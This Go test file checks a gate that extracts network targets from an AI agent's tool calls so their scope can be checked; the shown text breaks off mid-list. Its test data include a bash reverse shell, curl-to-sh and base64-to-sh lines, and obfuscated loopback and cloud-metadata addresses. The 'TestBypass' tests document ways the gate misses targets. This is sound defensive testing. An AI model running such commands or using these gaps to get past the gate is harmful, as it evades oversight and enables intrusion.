package intercept

import (
	"encoding/json"
	"slices"
	"testing"
)

func TestNormalizeTarget(t *testing.T) {
	cases := []struct {
		name string
		raw  string
		want Target
	}{
		{"case", "HTTPS://App.Example.COM/Admin", Target{TargetDomain, "app.example.com", 443}},
		{"trailing dot", "https://app.example.com./", Target{TargetDomain, "app.example.com", 443}},
		{"trailing dots", "http://example.com../", Target{TargetDomain, "example.com", 80}},
		{"trailing dots and port", "example.com...:8080", Target{TargetDomain, "example.com", 8080}},
		{"trailing dots on an address", "http://127.0.0.1../", Target{TargetIP, "127.0.0.1", 80}},
		{"userinfo", "https://user:p@ss@app.example.com/x", Target{TargetDomain, "app.example.com", 443}},
		{"userinfo that looks like a host", "http://pinned.example@evil.example/", Target{TargetDomain, "evil.example", 80}},
		{"ipv6 brackets", "http://[2001:DB8::1]/", Target{TargetIP, "2001:db8::1", 80}},
		{"ipv6 brackets and port", "http://[2001:db8::1]:8443/x", Target{TargetIP, "2001:db8::1", 8443}},
		{"ipv4-mapped ipv6", "http://[::ffff:203.0.113.7]/", Target{TargetIP, "203.0.113.7", 80}},
		{"decimal ipv4", "http://2130706433/", Target{TargetIP, "127.0.0.1", 80}},
		{"hex ipv4", "http://0x7f000001/", Target{TargetIP, "127.0.0.1", 80}},
		{"octal ipv4", "http://0177.0.0.1/", Target{TargetIP, "127.0.0.1", 80}},
		{"short ipv4", "http://127.1/", Target{TargetIP, "127.0.0.1", 80}},
		{"mixed ipv4 forms", "http://0xa9.254.0xa9fe/", Target{TargetIP, "169.254.169.254", 80}},
		{"punycode", "https://bücher.example/", Target{TargetDomain, "xn--bcher-kva.example", 443}},
		{"punycode kept", "https://xn--bcher-kva.example/", Target{TargetDomain, "xn--bcher-kva.example", 443}},
		{"default port http", "http://app.example.com", Target{TargetDomain, "app.example.com", 80}},
		{"default port https", "https://app.example.com?x=1", Target{TargetDomain, "app.example.com", 443}},
		{"default port ws", "ws://app.example.com/socket", Target{TargetDomain, "app.example.com", 80}},
		{"default port wss", "wss://app.example.com/socket", Target{TargetDomain, "app.example.com", 443}},
		{"default port ftp", "ftp://files.example.com/pub", Target{TargetDomain, "files.example.com", 21}},
		{"explicit port wins", "https://app.example.com:8443/", Target{TargetDomain, "app.example.com", 8443}},
		{"empty port is the default", "https://app.example.com:/", Target{TargetDomain, "app.example.com", 443}},
		{"port 0: scheme without a default", "ssh://git.example.com/repo", Target{TargetDomain, "git.example.com", 0}},
		{"port 0: bare host", "app.example.com", Target{TargetDomain, "app.example.com", 0}},
		{"host and port", "App.Example.com:8080", Target{TargetDomain, "app.example.com", 8080}},
		{"ip and port", "203.0.113.7:22", Target{TargetIP, "203.0.113.7", 22}},
		{"bare ipv6", "2001:db8::1", Target{TargetIP, "2001:db8::1", 0}},
		{"ipv6 zone dropped", "fe80::1%eth0", Target{TargetIP, "fe80::1", 0}},
		{"cidr is masked", "10.1.2.3/8", Target{TargetCIDR, "10.0.0.0/8", 0}},
		{"ipv6 cidr", "FD00::/8", Target{TargetCIDR, "fd00::/8", 0}},
		{"underscore label", "http://my_host.internal/", Target{TargetDomain, "my_host.internal", 80}},
		{"percent-encoded host", "http://%65vil.example/", Target{TargetDomain, "evil.example", 80}},
		{"percent-encoded address", "http://127.0.0.1%2e/x", Target{TargetIP, "127.0.0.1", 80}},
		{"a host no profile accepts is kept", "https://-odd-.example/", Target{TargetDomain, "-odd-.example", 443}},
	}
	for _, c := range cases {
		got, ok := NormalizeTarget(c.raw)
		if !ok || got != c.want {
			t.Errorf("%s: NormalizeTarget(%q) = %+v, %v; want %+v", c.name, c.raw, got, ok, c.want)
		}
	}
	for _, raw := range []string{"", "file:///etc/passwd", "http:///path", "http://app.example.com:99999/", "http://app.example.com:http/", "http://[::1", "10.0.0.0/99", "http://../"} {
		if got, ok := NormalizeTarget(raw); ok {
			t.Errorf("NormalizeTarget(%q) = %+v, want no target", raw, got)
		}
	}
	// One pass is enough: normalizing the written form of a normalized target
	// gives the same target.
	raws := []string{"http://example.com..", "http://example.com...:8080/", "http://127.1../", "2130706433:80"}
	for _, c := range cases {
		raws = append(raws, c.raw)
	}
	for _, raw := range raws {
		once, ok := NormalizeTarget(raw)
		if !ok {
			t.Errorf("NormalizeTarget(%q): no target", raw)
			continue
		}
		if twice, ok := NormalizeTarget(once.String()); !ok || twice != once {
			t.Errorf("NormalizeTarget(%q) = %+v, then NormalizeTarget(%q) = %+v, %v; want the same target", raw, once, once.String(), twice, ok)
		}
	}
}

// A client given no scheme parses the host as a URL host: the short, octal,
// decimal and hex forms of an IPv4 address reach the address they name.
func TestExtractTargetsSchemelessIPv4Forms(t *testing.T) {
	loop := func(port int) []Target { return []Target{{TargetIP, "127.0.0.1", port}} }
	cases := []struct {
		cmd  string
		want []Target
	}{
		// With a port: every form.
		{"curl 0177.0.0.1:8080", loop(8080)},
		{"curl 127.1:8080", loop(8080)},
		{"curl 2130706433:8080", loop(8080)},
		{"curl 0x7f000001:8080", loop(8080)},
		{"curl 0X7F000001:8080/admin", loop(8080)},
		{"curl -s 0x7f.1:8080 -o out", loop(8080)},
		{"curl 0xa9.254.0xa9fe:80/latest/meta-data/", []Target{{TargetIP, "169.254.169.254", 80}}},
		{"nc 10.1:4444", []Target{{TargetIP, "10.0.0.1", 4444}}},
		// Without a port: four parts are an address, as a dotted quad is.
		{"curl 0177.0.0.1", loop(0)},
		{"curl 0x7f.0.0.1/x", loop(0)},
		{"ping 0177.00.00.01", loop(0)},
		// The URL forms are unchanged.
		{"curl http://127.1:8080", loop(8080)},
		{"curl http://2130706433/", loop(80)},
		{"curl 127.0.0.1:8080", loop(8080)},
		{"curl 127.0.0.1", loop(0)},
		// Documented limit: a form that is not four parts names no target without
		// a port, since a number or a version reads the same way.
		{"curl 127.1", nil},
		{"curl 2130706433", nil},
		{"curl 0x7f000001", nil},
	}
	for _, c := range cases {
		wantTargets(t, "Bash "+c.cmd, targetsOf("Bash", command(c.cmd)), c.want...)
		wantTargets(t, "shell_send "+c.cmd, targetsOf("shell_send", map[string]string{"text": c.cmd + "\n"}), c.want...)
	}
	// Numbers, versions and file names are not hosts.
	for _, cmd := range []string{
		"sleep 10",
		"head -n 2130706433 f",
		"echo 1.2.3; pip install x==1.2.3",
		"cat file.0x1 a.0177.0.0.1",
		"printf '%d' 0x7f000001",
		"docker run -p 8080:80 img",
		"kubectl port-forward svc/db 5432:5432",
		"chown 1000:1000 f",
		"ffmpeg -ss 00:01:30 -i in.mp4; echo 12:30",
		"python3 -c 'print(a[1:3])'",
		"echo v127.1:8080 x-127.1:8080 /127.1:8080",
		"echo 127.1:99999 999.1:80 1.2.3.4.5:80",
	} {
		wantTargets(t, "Bash "+cmd, targetsOf("Bash", command(cmd)))
	}
}

// The same scheme-less forms stay targets when the shell or a client reads
// them behind a boundary: a parameter expansion, a /dev/tcp path, or a
// protocol-relative URL. A single slash is a path, and a name-version token is
// not an address.
func TestExtractTargetsSchemelessIPv4Contexts(t *testing.T) {
	loop := func(port int) []Target { return []Target{{TargetIP, "127.0.0.1", port}} }
	cases := []struct {
		cmd  string
		want []Target
	}{
		{"curl ${x-127.1:8080}", loop(8080)},
		{"curl ${x:-0x7f000001:8080}", loop(8080)},
		{"curl ${!x-0177.0.0.1:8080}", loop(8080)},
		{"exec 3<>/dev/tcp/0177.0.0.1/8080", loop(8080)},
		{"exec 3<>/dev/tcp/127.1/8080", loop(8080)},
		{"exec 3<>/dev/tcp/2130706433/8080", loop(8080)},
		{"exec 3<>/dev/udp/0x7f000001/8080", loop(8080)},
		{"curl //127.1:8080", loop(8080)},
		{"curl //0177.0.0.1:8080", loop(8080)},
	}
	for _, c := range cases {
		wantTargets(t, "Bash "+c.cmd, targetsOf("Bash", command(c.cmd)), c.want...)
	}
	for _, cmd := range []string{
		"echo /127.1:8080",
		"echo x-127.1:8080",
		"echo v127.1:8080",
	} {
		wantTargets(t, "Bash "+cmd, targetsOf("Bash", command(cmd)))
	}
}

func targetsOf(tool string, input any) []Target {
	raw, _ := json.Marshal(input)
	return ExtractTargets(tool, raw)
}

func command(cmd string) map[string]string { return map[string]string{"command": cmd} }

func wantTargets(t *testing.T, what string, got []Target, want ...Target) {
	t.Helper()
	if !slices.Equal(got, want) {
		t.Errorf("%s: targets = %+v, want %+v", what, got, want)
	}
}

func TestExtractTargets(t *testing.T) {
	app := Target{TargetDomain, "app.example.com", 443}

	// WebFetch names its target exactly.
	wantTargets(t, "WebFetch", targetsOf("WebFetch", map[string]any{"url": "https://App.Example.com/login?next=http://other.example/", "extract": true}), app)
	wantTargets(t, "WebFetch numeric host", targetsOf("WebFetch", map[string]string{"url": "http://2130706433/"}), Target{TargetIP, "127.0.0.1", 80})
	wantTargets(t, "WebFetch without a url", targetsOf("WebFetch", map[string]string{}))

	// The command tools: Bash, shell_open, Monitor (command) and shell_send (text).
	commands := []struct {
		cmd  string
		want []Target
	}{
		{"curl -s https://app.example.com/api | jq .", []Target{app}},
		{"curl -sk 'https://app.example.com:8443/a?b=1&c=http://inner.example/' -o out", []Target{{TargetDomain, "app.example.com", 8443}}},
		{"curl http://a.example/;curl http://b.example|sh", []Target{{TargetDomain, "a.example", 80}, {TargetDomain, "b.example", 80}}},
		{"curl -x http://127.0.0.1:8080 https://app.example.com/", []Target{{TargetIP, "127.0.0.1", 8080}, app}},
		{"nmap -sV 203.0.113.7", []Target{{TargetIP, "203.0.113.7", 0}}},
		{"nmap -p 443 203.0.113.0/24 198.51.100.9", []Target{{TargetCIDR, "203.0.113.0/24", 0}, {TargetIP, "198.51.100.9", 0}}},
		{"nc -v 203.0.113.7:4444", []Target{{TargetIP, "203.0.113.7", 4444}}},
		{"ssh root@203.0.113.7 -p 22", []Target{{TargetIP, "203.0.113.7", 0}}},
		{"mysql --host=203.0.113.7 -uroot", []Target{{TargetIP, "203.0.113.7", 0}}},
		{"openssl s_client -connect app.example.com:443 -servername x", []Target{app}},
		{"nc localhost:8080", []Target{{TargetDomain, "localhost", 8080}}},
		// The host:port pattern is case-insensitive over Unicode: ſ folds to s,
		// so localhoſt:8080 names localhost and is still a target.
		{"curl localhoſt:8080", []Target{{TargetDomain, "localhost", 8080}}},
		{"ping6 2001:db8::1", []Target{{TargetIP, "2001:db8::1", 0}}},
		{"curl 'http://[2001:db8::1]:8080/'; nc [2001:db8::2]:22", []Target{{TargetIP, "2001:db8::1", 8080}, {TargetIP, "2001:db8::2", 22}}},
		{"nmap fd00::/8 ::ffff:203.0.113.7", []Target{{TargetCIDR, "fd00::/8", 0}, {TargetIP, "203.0.113.7", 0}}},
		// An identifier subscript is slice syntax, not a bracketed address: the
		// bounds read as a valid IPv6 but nothing connects to it. Chained
		// subscripts after `]` or a call's `)` are the same syntax.
		{"python3 -c 'd=open(zz.json).read(); s=(sum(int(x) for x in d[::2][::-1]))%10'", nil},
		{`awk '{n[1::2]=$1}' f`, nil},
		{"print(a[1][::2])", nil},
		{"python3 -c 'print(f()[::2])'", nil},
		{"curl -6 'http://[::2]:8080/x'", []Target{{TargetIP, "::2", 8080}}},
		{"ping6 [::1]", []Target{{TargetIP, "::1", 0}}},
		{"ping6 [fe80::1%eth0]", []Target{{TargetIP, "fe80::1", 0}}},
		{"curl https://app.example.com/a https://APP.example.com/b", []Target{app}},
		{"git clone git+ssh://git@code.example.com/x.git", []Target{{TargetDomain, "code.example.com", 0}}},
		{"scp f 203.0.113.7:/tmp/f", []Target{{TargetIP, "203.0.113.7", 0}}},
		// A reverse-DNS app scheme's authority is an application callback label,
		// not a host: a dotted scheme with a single dotless authority and no port
		// is not a target, including inside a heredoc body. No network scheme
		// contains a dot, so dropping these cannot drop a dialable host.
		{"cat > out.txt <<EOF\nlink: com.example.app://oauth\nEOF", nil},
		{"echo org.vendor.product://auth-code", nil},
		{"echo COM.Example.App://Callback", nil},
		// Custom app deep-link schemes without a port and with a single dotless
		// label (e.g. "myapp://callback") are app routes, not network hosts.
		{"echo myapp://callback", nil},
		{"echo myapp://oauth/done?code=123", nil},
		// Android ContentProvider, package, and non-network intent URIs are not
		// network targets.
		{"adb shell content query --uri content://com.app.provider/users", nil},
		{"adb shell pm path package:com.example.app", nil},
		{"adb shell am start -d 'intent://action#Intent;package=com.example.app;scheme=myapp;end'", nil},
		{"adb shell am start -d 'intent://host/path#Intent;package=com.example.app;end'", nil},
		// What a client could dial stays a target: a dotless scheme's single
		// label, any scheme with an explicit port, a dotted host, and localhost.
		{"curl http://intranet/", []Target{{TargetDomain, "intranet", 80}}},
		{"redis-cli -u redis://cache:6379", []Target{{TargetDomain, "cache", 6379}}},
		{"git clone ssh://git.example.com/x", []Target{{TargetDomain, "git.example.com", 0}}},
		{"curl gopher://localhost/", []Target{{TargetDomain, "localhost", 0}}},
		// A dialable scheme's single dotless label with no explicit port is a
		// host, not an app label: it must still reach the gate.
		{"git clone ssh://buildbox/repo", []Target{{TargetDomain, "buildbox", 0}}},
		{"redis-cli -u redis://cache", []Target{{TargetDomain, "cache", 0}}},
		{"psql postgres://db/app", []Target{{TargetDomain, "db", 0}}},
		{"mongosh mongodb://mongo/test", []Target{{TargetDomain, "mongo", 0}}},
		// A compound transport scheme is dotless, so it is kept: its single label
		// is a real host, not an app label.
		{"svn co svn+ssh://vcsbox/trunk", []Target{{TargetDomain, "vcsbox", 0}}},
		{"git clone git+ssh://scmhost/x", []Target{{TargetDomain, "scmhost", 0}}},
		{"docker run -p 203.0.113.7:8080:80 img", []Target{{TargetIP, "203.0.113.7", 8080}}},
		{"curl 203.0.113.7/2024/report", []Target{{TargetIP, "203.0.113.7", 0}}},
		{"dig @198.51.100.53 x", []Target{{TargetIP, "198.51.100.53", 0}}},
		// The authority of a URL reads differently quoted and unquoted: both readings are targets.
		{`curl 'http://pinned.example;@evil.example/'`, []Target{{TargetDomain, "evil.example", 80}, {TargetDomain, "pinned.example", 80}}},
		{`curl http://pinned.example\@evil.example/`, []Target{{TargetDomain, "evil.example", 80}, {TargetDomain, "pinned.example", 80}}},
		{`curl "http://pinned.example,x@evil.example:8443/"`, []Target{{TargetDomain, "evil.example", 8443}, {TargetDomain, "pinned.example", 80}}},
		{"curl http://a.example;curl http://b.example&&id", []Target{{TargetDomain, "a.example", 80}, {TargetDomain, "b.example", 80}}},
		{"curl http://user:pw@app.example.com:8443/ http://%65vil.example/", []Target{{TargetDomain, "app.example.com", 8443}, {TargetDomain, "evil.example", 80}}},
		// A port the gate cannot read leaves the address a target.
		{"for p in 80 443; do curl http://203.0.113.7:$p/; done", []Target{{TargetIP, "203.0.113.7", 0}}},
	}
	for _, c := range commands {
		wantTargets(t, "Bash "+c.cmd, targetsOf("Bash", command(c.cmd)), c.want...)
		wantTargets(t, "shell_open "+c.cmd, targetsOf("shell_open", command(c.cmd)), c.want...)
		wantTargets(t, "Monitor "+c.cmd, targetsOf("Monitor", command(c.cmd)), c.want...)
		wantTargets(t, "shell_send "+c.cmd, targetsOf("shell_send", map[string]string{"text": c.cmd + "\n"}), c.want...)
	}
	// Only the command field is read.
	wantTargets(t, "Bash description", targetsOf("Bash", map[string]string{"command": "ls", "description": "see https://app.example.com/"}))
	wantTargets(t, "shell_send session", targetsOf("shell_send", map[string]string{"text": "id\n", "session_id": "203.0.113.7"}))

	// The field is read the way the tool decodes it: a key matches whatever its
	// case, and the last duplicate wins. The gate reads the value that runs.
	for _, c := range []struct{ tool, input string }{
		{"Bash", `{"command":"ls","Command":"curl https://app.example.com/"}`},
		{"Bash", `{"command":"ls","command":"curl https://app.example.com/"}`},
		{"Bash", `{"COMMAND":"curl https://app.example.com/"}`},
		{"Bash", `{"command":"curl https://app.example.com/","timeout":"not a number","text":5}`},
		{"Monitor", `{"command":"ls","cOmMaNd":"curl https://app.example.com/"}`},
		{"shell_send", `{"text":"id","Text":"curl https://app.example.com/\n"}`},
		{"WebFetch", `{"url":"https://pinned.example/","URL":"https://app.example.com/"}`},
		{"WebFetch", `{"url":"https://pinned.example/","url":"https://app.example.com/"}`},
		{"ExecuteExtraTool", `{"tool_name":"list_assets","Tool_Name":"mcp__x__y","params":{"u":"https://pinned.example/"},"PARAMS":{"u":"https://app.example.com/"}}`},
	} {
		wantTargets(t, c.tool+" "+c.input, ExtractTargets(c.tool, []byte(c.input)), app)
	}
	wantTargets(t, "first duplicate does not run", ExtractTargets("Bash", []byte(`{"command":"curl https://app.example.com/","Command":"ls"}`)))
	// A tool the gate does not know may keep either value of a duplicated key: both are read.
	wantTargets(t, "duplicate key, unknown tool", ExtractTargets("mcp__scan__run", []byte(`{"url":"https://app.example.com/","url":"https://other.example.com/"}`)),
		app, Target{TargetDomain, "other.example.com", 443})

	// Things that look close to a target and are not one.
	for _, cmd := range []string{
		"sleep 300; echo 2130706433",
		"pip install requests==2.31.0 && python3 --version",
		"echo v1.2.3.4 > version; tar xf app-1.2.3.4.tgz",
		"date +%H:%M:%S; echo 12:30:45",
		"curl -u admin:1234 -H 'X-Id: 7' file:///etc/hosts",
		"docker run redis:7 && docker pull python:3.12",
		"chown user:1000 f; chmod 600 key.pem",
		"ip link show; echo 00:11:22:33:44:55",
		"echo 999.1.1.1 1.2.3 1.2.3.4.5",
		"python3 -c 'print(a[::-1])'; g++ -std=c++17 x.cc && echo std::cout",
		"cat ./src/main.go:42",
	} {
		wantTargets(t, "Bash "+cmd, targetsOf("Bash", command(cmd)))
	}
}

func TestExtractTargetsVersionTokensAndBoundaries(t *testing.T) {
	app := Target{TargetDomain, "app.example.com", 443}
	cases := []struct {
		name string
		cmd  string
		want []Target
	}{
		{
			name: "chrome user-agent in curl",
			cmd:  `curl -s -H "User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36" https://app.example.com/`,
			want: []Target{app},
		},
		{
			name: "other browser and client UA version tokens",
			cmd:  `curl -A "Mozilla/5.0 Chrome/156.0.0.0 CriOS/156.0.0.0 Edg/156.0.0.0 EdgA/156.0.0.0 OPR/112.0.0.0 Version/1.2.3.4 Go-http-client/1.2.3.4" https://app.example.com/`,
			want: []Target{app},
		},
		{
			name: "version token with a port or prefix suffix stays a target",
			cmd:  `curl 156.0.0.0:443 10.0.0.0/24`,
			want: []Target{{TargetIP, "156.0.0.0", 443}, {TargetCIDR, "10.0.0.0/24", 0}},
		},
		{
			name: "UA version with a port is requested, not dropped",
			cmd:  `curl -H "User-Agent: Chrome/156.0.0.0:443" https://app.example.com/`,
			want: []Target{app, {TargetIP, "156.0.0.0", 443}},
		},
		{
			name: "shell parameter default expansion stays a target",
			cmd:  `curl ${x-192.0.2.10}`,
			want: []Target{{TargetIP, "192.0.2.10", 0}},
		},
		{
			name: "indirect parameter default expansion stays a target",
			cmd:  `x=y; curl ${!x-192.0.2.10}`,
			want: []Target{{TargetIP, "192.0.2.10", 0}},
		},
		{
			name: "shell parameter default in an authority stays a target",
			cmd:  `curl http://${x-192.0.2.10}:8080/admin`,
			want: []Target{{TargetIP, "192.0.2.10", 0}},
		},
		{
			name: "shell parameter default CIDR stays a target",
			cmd:  `nmap ${x-10.0.0.0/24}`,
			want: []Target{{TargetCIDR, "10.0.0.0/24", 0}},
		},
		{
			name: "quoted /dev/tcp path stays a target",
			cmd:  `exec 3<>'/dev/'tcp/203.0.113.1/4444`,
			want: []Target{{TargetIP, "203.0.113.1", 0}},
		},
		{
			name: "doubly quoted /dev/tcp path stays a target",
			cmd:  `exec 3<>/dev/''tcp/203.0.113.1/4444`,
			want: []Target{{TargetIP, "203.0.113.1", 0}},
		},
		{
			name: "quoted /dev/udp path stays a target",
			cmd:  `exec 3<>/dev/""udp/10.0.0.1/53`,
			want: []Target{{TargetIP, "10.0.0.1", 0}},
		},
		{
			name: "protocol path with a port stays a target",
			cmd:  `echo tcp/192.0.2.10:8080`,
			want: []Target{{TargetIP, "192.0.2.10", 8080}},
		},
		{
			name: "network prefix stays a target",
			cmd:  `echo net/10.0.0.0/24`,
			want: []Target{{TargetCIDR, "10.0.0.0/24", 0}},
		},
		{
			name: "hyphen-delimited version token",
			cmd:  `tar xf app-1.2.3.4 && echo chromium-156.0.0.0`,
			want: nil,
		},
		{
			name: "chrome UA with bare IPv4 target",
			cmd:  `curl -H "User-Agent: Mozilla/5.0 Chrome/156.0.0.0 Safari/537.36" 192.0.2.10`,
			want: []Target{{TargetIP, "192.0.2.10", 0}},
		},
		{
			name: "chrome UA with same IPv4 as bare target",
			cmd:  `curl -H "User-Agent: Chrome/156.0.0.0" 156.0.0.0`,
			want: []Target{{TargetIP, "156.0.0.0", 0}},
		},
		{
			name: "chrome UA with http URL IPv4 target",
			cmd:  `curl -H "User-Agent: Chrome/156.0.0.0" http://156.0.0.1/`,
			want: []Target{{TargetIP, "156.0.0.1", 80}},
		},
		{
			name: "chrome UA with Host header IPv4 and loopback URL",
			cmd:  `curl -H "User-Agent: Chrome/156.0.0.0" -H "Host: 192.168.1.1" http://127.0.0.1`,
			want: []Target{{TargetIP, "127.0.0.1", 80}, {TargetIP, "192.168.1.1", 0}},
		},
		{
			name: "chrome UA with IPv4:port target",
			cmd:  `curl -H "User-Agent: Chrome/156.0.0.0" 156.0.0.1:8443`,
			want: []Target{{TargetIP, "156.0.0.1", 8443}},
		},
		{
			name: "chrome UA with CIDR target",
			cmd:  `nmap -sV --script-args http.useragent=Chrome/156.0.0.0 10.0.0.0/24`,
			want: []Target{{TargetCIDR, "10.0.0.0/24", 0}},
		},
		{
			name: "bash /dev/tcp path stays a target",
			cmd:  `bash -i >& /dev/tcp/203.0.113.1/4444 0>&1`,
			want: []Target{{TargetIP, "203.0.113.1", 4444}},
		},
		{
			name: "bash /dev/udp path stays a target",
			cmd:  `exec 3<>/dev/udp/10.0.0.1/53`,
			want: []Target{{TargetIP, "10.0.0.1", 53}},
		},
		{
			name: "numeric prefix before slash stays a target",
			cmd:  `echo 2024/192.0.2.10`,
			want: []Target{{TargetIP, "192.0.2.10", 0}},
		},
		{
			name: "double slash before IPv4 stays a target",
			cmd:  `curl //192.0.2.10/`,
			want: []Target{{TargetIP, "192.0.2.10", 0}},
		},
		{
			name: "hyphenated IPv4 range keeps both endpoints",
			cmd:  `nmap 192.0.2.1-192.0.2.10`,
			want: []Target{{TargetIP, "192.0.2.1", 0}, {TargetIP, "192.0.2.10", 0}},
		},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			wantTargets(t, "Bash", targetsOf("Bash", command(c.cmd)), c.want...)
			wantTargets(t, "shell_open", targetsOf("shell_open", command(c.cmd)), c.want...)
			wantTargets(t, "Monitor", targetsOf("Monitor", command(c.cmd)), c.want...)
			wantTargets(t, "shell_send", targetsOf("shell_send", map[string]string{"text": c.cmd + "\n"}), c.want...)
		})
	}

	// Unknown tools also scan string leaves with the same rule.
	wantTargets(t, "unknown tool UA header", targetsOf("mcp__http__request", map[string]any{
		"url":     "https://app.example.com/",
		"headers": map[string]string{"User-Agent": "Mozilla/5.0 Chrome/156.0.0.0 Safari/537.36"},
	}), app)
}

// py_exec is read like a tool the gate does not know: every string is scanned, so
// the literal targets of the code are found, also in a repeated key. The last two
// cases document what is not seen: a bare host name, and a name built when it runs.
func TestExtractPyExecTargets(t *testing.T) {
	code := func(c string) []Target { return targetsOf("py_exec", map[string]string{"code": c}) }
	wantTargets(t, "url", code(`requests.get("https://app.example.com/x")`), Target{TargetDomain, "app.example.com", 443})
	wantTargets(t, "address", code(`s.connect(("203.0.113.7", 8080))`), Target{TargetIP, "203.0.113.7", 0})
	wantTargets(t, "host and port", code(`open_connection("db.example.com:5432")`), Target{TargetDomain, "db.example.com", 5432})
	wantTargets(t, "repeated key", ExtractTargets("py_exec", []byte(`{"code":"get('http://203.0.113.7:81/')","code":"get('http://203.0.113.8:81/')"}`)),
		Target{TargetIP, "203.0.113.7", 81}, Target{TargetIP, "203.0.113.8", 81})
	wantTargets(t, "bare host", code(`HTTPSConnection("app.example.com")`))
	wantTargets(t, "built name", code(`requests.get(f"https://{host}/")`))
}

// Every MCP tool and every deferred custom tool is called through
// ExecuteExtraTool: the gate reads the inner tool name and its parameters.
func TestExtractUnwrapsExecuteExtraTool(t *testing.T) {
	app := Target{TargetDomain, "app.example.com", 443}
	call := func(tool string, params any) []Target {
		return targetsOf("ExecuteExtraTool", map[string]any{"tool_name": tool, "params": params})
	}
	wantTargets(t, "mcp tool", call("mcp__browser__navigate", map[string]string{"url": "https://app.example.com/"}), app)
	wantTargets(t, "inner WebFetch", call("WebFetch", map[string]string{"url": "https://app.example.com/x"}), app)
	wantTargets(t, "inner Bash", call("Bash", map[string]string{"command": "nmap 203.0.113.7", "description": "https://app.example.com/"}),
		Target{TargetIP, "203.0.113.7", 0})
	wantTargets(t, "inner tool without a target", call("list_assets", map[string]string{"q": "https://app.example.com/"}))
	wantTargets(t, "no params", targetsOf("ExecuteExtraTool", map[string]any{"tool_name": "mcp__scan__run"}))
	// A call that does not name its inner tool is read as a whole.
	wantTargets(t, "no tool name", targetsOf("ExecuteExtraTool", map[string]any{"params": map[string]string{"url": "https://app.example.com/"}}), app)
	// The wrapper is unwrapped once: a nested wrapper is read as an unknown tool.
	wantTargets(t, "nested", call("ExecuteExtraTool", map[string]any{"tool_name": "list_assets", "params": map[string]string{"q": "https://app.example.com/"}}), app)
}

func TestExtractSkipsNoTargetTools(t *testing.T) {
	input := map[string]any{
		"query": "site:app.example.com 203.0.113.7", "file_path": "/tmp/203.0.113.7.txt", "content": "curl https://app.example.com/",
		"url": "https://app.example.com/", "command": "nmap 203.0.113.7", "items": []any{map[string]any{"url": "https://app.example.com:8443/"}},
	}
	for _, tool := range []string{
		"web_search", "Read", "Write", "Edit", "MultiEdit", "LS", "Glob", "Grep", "TodoWrite", "sleep",
		"TaskOutput", "TaskStop", "TaskList",
		"add_intent", "insert_assets", "report_finding", "record_fact", "add_task_scope", "graph_overview",
		"spawn_task", "ask_operator", "traffic_search", "traffic_get", "traffic_blob", "traffic_messages", "diff_identity", "traffic_surface", "traffic_object_flow", "traffic_blind_diff", "traffic_ai_surface", "traffic_signals",
	} {
		wantTargets(t, tool, targetsOf(tool, input))
	}
}

// A tool the gate does not know is scanned, not skipped: a tool added later is
// gated by default.
func TestExtractUnknownToolScansStringLeaves(t *testing.T) {
	input := map[string]any{
		"target":  "203.0.113.7",
		"options": map[string]any{"proxy": "http://127.0.0.1:8080", "ports": []any{"443", 8443}, "deep": true},
		"urls":    []any{"https://app.example.com/a", map[string]any{"u": "https://app.example.com/b"}, "ftp://files.example.com"},
		"note":    "x.py and README.md are files",
	}
	// In the order of the sorted keys: options, target, urls.
	want := []Target{
		{TargetIP, "127.0.0.1", 8080}, {TargetIP, "203.0.113.7", 0},
		{TargetDomain, "app.example.com", 443}, {TargetDomain, "files.example.com", 21},
	}
	for _, tool := range []string{"mcp__scan__run", "my_custom_http_tool", "SomeToolAddedLater", "create_mcp", "create_custom_tool"} {
		wantTargets(t, tool, targetsOf(tool, input), want...)
	}
	wantTargets(t, "input that is not JSON", ExtractTargets("mcp__scan__run", []byte("https://app.example.com/")))
}

// A bare name is not a target in a command: a file name is a valid host name,
// so reading bare names would ask on every script run.
func TestExtractDoesNotTreatFileNamesAsHosts(t *testing.T) {
	for _, cmd := range []string{
		"python3 x.py", "node server.js --watch", "cat notes.txt README.md", "bash ./run.sh && go test ./...",
		"tar czf out.tar.gz data.json", "ls app.example.com.har", "vim config.yaml", "./exploit.py --out result.io",
	} {
		wantTargets(t, cmd, targetsOf("Bash", command(cmd)))
	}
}

// The tests below document what the gate does NOT see. A subprocess path is
// advisory: the gate detects a declared target and cannot prevent an undeclared
// connection. Each asserts that no target is extracted, which is the gap. They
// change only if that decision changes.

func TestBypass_BareHostnameNotExtracted(t *testing.T) {
	for _, cmd := range []string{"nmap app.example.com", "ping -c1 app.example.com", "curl app.example.com/login", "ssh root@app.example.com", "nc db 5432"} {
		wantTargets(t, cmd, targetsOf("Bash", command(cmd)))
	}
}

func TestBypass_EncodedCommandHidesTarget(t *testing.T) {
	for _, cmd := range []string{
		"echo Y3VybCBodHRwczovL2FwcC5leGFtcGxlLmNvbS8= | base64 -d | sh",
		`python3 -c "import urllib.request as u; u.urlopen('https:/'+'/app.example'+'.com/')"`,
		"H=app.example; curl $H.com",
		"curl http://$TARGET/login https://${HOST}:8443/",
		"curl 'http://{app.example.com}/'",
	} {
		wantTargets(t, cmd, targetsOf("Bash", command(cmd)))
	}
}

func TestBypass_ScriptFileHidesTarget(t *testing.T) {
	// The target is in the file, or in a list the tool reads.
	for _, cmd := range []string{"python3 exploit.py", "bash scan.sh", "nmap -iL targets.txt", "nuclei -l hosts.txt"} {
		wantTargets(t, cmd, targetsOf("Bash", command(cmd)))
	}
}

func TestBypass_SplitKeystrokesHideTarget(t *testing.T) {
	// One address typed into an interactive shell in pieces: no call names it.
	for _, text := range []string{"nc 203.0.", "113.7 44", "44\n"} {
		wantTargets(t, text, targetsOf("shell_send", map[string]string{"text": text}))
	}
}

func TestBypass_CustomScriptCodeNotScanned(t *testing.T) {
	// A custom script tool is called with its parameters only; the target is in
	// the stored code, which the hook never sees.
	wantTargets(t, "custom script tool", targetsOf("my_script_tool", map[string]any{"path": "/login", "retries": 3}))
}

func TestExtractTargetsAndroidURIsAndCustomSchemes(t *testing.T) {
	// Android app URIs and dotless custom deep links without a port produce no targets.
	for _, cmd := range []string{
		"adb shell content query --uri content://com.app.provider/users",
		"adb shell content query --uri content://com.app.provider/users/1?sort=asc",
		"adb shell content query --uri content://0@com.app.provider/users",
		"adb shell content query --uri content://settings/secure",
		"echo CONTENT://COM.APP.PROVIDER/Items",
		"adb shell pm path package:com.example.app",
		"adb shell am start -a android.settings.APPLICATION_DETAILS_SETTINGS -d package:com.example.app",
		"adb shell am start -d myapp://callback",
